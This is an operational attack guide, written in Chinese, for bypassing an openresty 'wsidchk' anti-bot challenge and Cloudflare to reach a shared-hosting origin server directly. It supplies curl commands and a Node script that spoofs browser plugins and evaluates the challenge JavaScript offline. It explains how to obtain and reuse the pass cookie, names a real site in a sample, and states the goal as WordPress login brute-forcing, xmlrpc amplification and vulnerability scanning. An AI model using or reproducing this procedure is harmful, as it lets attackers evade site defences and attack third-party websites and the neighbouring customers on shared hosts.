# openresty wsidchk 反机器人挑战 —— 离线算解 + Cookie 复用直连源站

## 0. 结论先行

- 指纹：直连源站 IP（Host 写目标 vhost）无 Cookie 时 `Server: openresty/1.31.1.1`，`Content-Length` ≈ 11981，标题 `One moment, please...`。
- 挑战逻辑 100% 在页面内联 JS 里，无服务端秘密、无 PoW，节点脚本可在毫秒级算出答案。
- 换取 `wssplashchk` Cookie（Domain 级、`Max-Age=3600`），1 小时内可反复直取源站 LiteSpeed 原件，响应里没有 `CF-RAY`。
- 效果：Cloudflare 的隐藏源站、WAF、限速全部失效，后续所有攻击（WP 登录爆破、插件漏洞）都直接落在源站上，不经边缘。

## 1. 前置条件

1. 已取得源站 IP：`/cpanel` `/whm` `/webmail` 的 301 `Location` 里泄露 `serverXX.shared.spaceship.host`，再经 DoH 解析成 A 记录（本机 DNS 常被 TUN 劫持成 198.18.x，不可信）。参见同族条目 `cpanel-301-location-origin-host-leak-cf-bypass`。
2. 本机有 node（实测 v24.19.0）。
3. **必须**用 `https://<IP>/...` + `-H "Host: <vhost>"`（IP 字面量即无 SNI）。用域名 URL 会让本地代理/流量栈按 SNI 把你送回 Cloudflare 边缘，永远拿不到 openresty 挑战页。
4. 全程 `curl --noproxy '*'`（或 python `trust_env=False`）。

## 2. 第 1 步：取挑战页

```bash
curl.exe -s -k --noproxy "*" -m 20 -o pg.html -D - https://<ORIGIN_IP>/ \
  -H "Host: <VHOST>" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
```

判定成立：

```
HTTP/1.1 200 OK
Server: openresty/1.31.1.1
Content-Length: 11981
Content-Type: text/html; charset=utf-8
...
<title>One moment, please...</title>
```

页面内联脚本里含一条静态提交路径（形如 `/<40 位 hex>`）。**从页面里取，不要硬编码**——不同宿主/不同时间可能不同。

非挑战页的两种正常干扰：
- `Server: cloudflare` / 有 `CF-RAY` → 你打到了边缘，IP/SNI 姿势错了。
- `Server: LiteSpeed` + 163B + `/cgi-sys/defaultwebpage.cgi` → 该 vhost 不在这台机器上，换 IP 或换 Host。

## 3. 第 2 步：桩 DOM 离线算解

挑战页靠 `document.getElementById` / `createElement` 造 hidden form，把 5 个字段塞进 input 再 `form.submit()`。所以只要提供最小 DOM 桩并劫持 `submit`，把页面脚本原样 `eval` 就能拿到答案。

`navigator.plugins` / `navigator.mimeTypes` 必须伪造（页面有 pluginArraySpoofing 检测），否则脚本会走进死分支、不产生提交。

```js
#!/usr/bin/env node
// solve_wsidchk.js <challenge.html> <vhost>
// 按实测路径重写的通用版（原始 chall4/chall5.js 为一次性调试脚本，未留存全文）
const fs = require('fs');
const html  = fs.readFileSync(process.argv[2], 'utf8');
const VHOST = process.argv[3];

let out = null;
function El(tag) {
  return {
    tagName: String(tag || 'div').toUpperCase(),
    style: {}, childNodes: [], value: '', name: '', type: '',
    setAttribute(k, v) { this[k] = v; },
    getAttribute(k) { return this[k]; },
    appendChild(c) { this.childNodes.push(c); return c; },
    addEventListener() {}, removeEventListener() {},
    focus() {}, click() {},
    // 真正的提交点：遍历子树收集 name/value
    submit() {
      const acc = {};
      (function walk(n) {
        (n.childNodes || []).forEach(walk);
        if (n.tagName === 'INPUT' && n.name) acc[n.name] = n.value;
      })(this);
      out = acc;
    },
  };
}

global.document = {
  getElementById: () => El('div'),
  createElement:  t  => El(t),
  getElementsByTagName: () => [],
  querySelector: () => El('div'),
  addEventListener() {}, write() {}, cookie: '',
  body: El('body'), documentElement: El('html'),
};
// 关键：插件数组必须是"真数组"，页面会读 length / 遍历 name
global.navigator = {
  userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  platform: 'Win32', language: 'zh-CN', languages: ['zh-CN', 'en'],
  plugins: [{ name: 'PDF Viewer', filename: 'internal-pdf-viewer', length: 1 },
            { name: 'Chrome PDF Viewer', filename: 'internal-pdf-viewer', length: 1 }],
  mimeTypes: [{ type: 'application/pdf' }, { type: 'text/pdf' }],
};
global.window   = global;
global.screen   = { width: 1920, height: 1080, colorDepth: 24 };
global.location = { href: `https://${VHOST}/`, protocol: 'https:', host: VHOST,
                    hostname: VHOST, pathname: '/', search: '', reload() {} };

// 逐个执行内联脚本（挑战页有时分多段，且有 IIFE / setTimeout）
const scripts = [...html.matchAll(/<script[^>]*>([\s\S]*?)<\/script>/gi)].map(m => m[1]);
for (const s of scripts) {
  try { (0, eval)(s); } catch (e) { /* 无关脚本（统计/外链）忽略 */ }
}

if (!out) { console.error('[-] 未捕获到 form.submit，检查 DOM 桩或插件数组'); process.exit(1); }
out.ts = out.ts || String(Math.floor(Date.now() / 1000));
console.log(JSON.stringify(out));
```

输出（实测样例，字段值随 ts 变化）：

```json
{"wsidchk":6973033,"pdata":"https%3A%2F%2Fnb9game.com","id":"7fa3b767c460b54a2be4d49030b349c7","ts":"1793832283","cttl":"0"}
```

要点：
- `wsidchk` 是页面里一串布尔/算术表达式的求值结果（本例 6973033），照算即可，不要试图猜。
- `pdata` 是 **URL 编码过**的目标 URL（`https%3A%2F%2F<vhost>`），提交时不要再编一次。
- `id` 是页面里的 32 位 hex 常量；`cttl` 取 `0`。
- `ts` 为当前 epoch 秒，服务端有时钟容忍窗口，算完立刻提交。

## 4. 第 3 步：换取通行 Cookie

```bash
curl.exe -s -k --noproxy "*" -c cjc.txt -D - -o NUL \
  "https://<ORIGIN_IP>/<CHALLENGE_PATH>?wsidchk=6973033&pdata=https%3A%2F%2F<VHOST>&id=<32HEX>&ts=<EPOCH>&cttl=0" \
  -H "Host: <VHOST>"
```

成功回显：

```
HTTP/1.1 302 Moved Temporarily
Location: https://<VHOST>/
Set-Cookie: wssplashchk=<HASH>.<EXPIRY_EPOCH>.1; Path=/; Domain=<VHOST>; Max-Age=3600; HttpOnly; SameSite=Lax
```

- Cookie 值格式：`<40 位 hex>.<expiry epoch>.<1>`，expiry ≈ ts + 3600。
- `Domain=<VHOST>` ⇒ **同域所有子域共用**，一次算解可覆盖整个品牌的子域面。
- 过期就重跑第 1–3 步，成本约 10 秒；不要去爆破签名。

## 5. 第 4 步：带 Cookie 直连源站

```bash
curl.exe -s -k --noproxy "*" -b cjc.txt -D - https://<ORIGIN_IP>/wp-login.php -H "Host: <VHOST>"
```

判据（三件套，缺一不算成功）：

```
HTTP/1.1 200 OK
Content-Length: 7577
Server: LiteSpeed
x-turbo-charged-by: LiteSpeed
...
<title>Log In ‹ <SITE> — WordPress</title>
```

且**没有 `CF-RAY`**。看到 LiteSpeed 头 + 无 CF-RAY = 已经完整绕过 Cloudflare，后续请求全部落在源站。

## 6. 失败模式速查

| 现象 | 原因 |
|---|---|
| `1020` / `Server: cloudflare` / 有 `CF-RAY` | 用了域名 URL 或带 SNI，流量回了边缘；改 `https://<IP>/` + Host 头 |
| 仍返回 challenge 页 | 参数算错：UA 与算解时不一致 / 漏 `cttl` / `pdata` 编码层数错 / `ts` 过期 |
| node 报 `document is not defined` 或拿不到字段 | DOM 桩不完整，特别是 `navigator.plugins`、`mimeTypes`、`form.submit` |
| 163B + `/cgi-sys/defaultwebpage.cgi` | vhost 不在这台服务器（共享主机同 IP 多客户），换 IP |
| 301 → Location 指向别的 `serverXX.shared.spaceship.host:2083` | 正常，这是第 1 步的源站 IP 泄露面，不是失败 |
| 提交后 302 但 Cookie 名字不是 `wssplashchk` | 目标不是同款网关，另案处理 |

## 7. 影响面

绕过后可直接对源站做：WP 登录页口令尝试（无 Cloudflare 限速/托管规则）、`xmlrpc.php` 放大、插件/CVE 探测、任意路径扫描。由于源站是 cPanel 共享主机，同一台机上还有别的客户 vhost，所有请求都带 `Host:` 精确指定，避免打到邻居站点。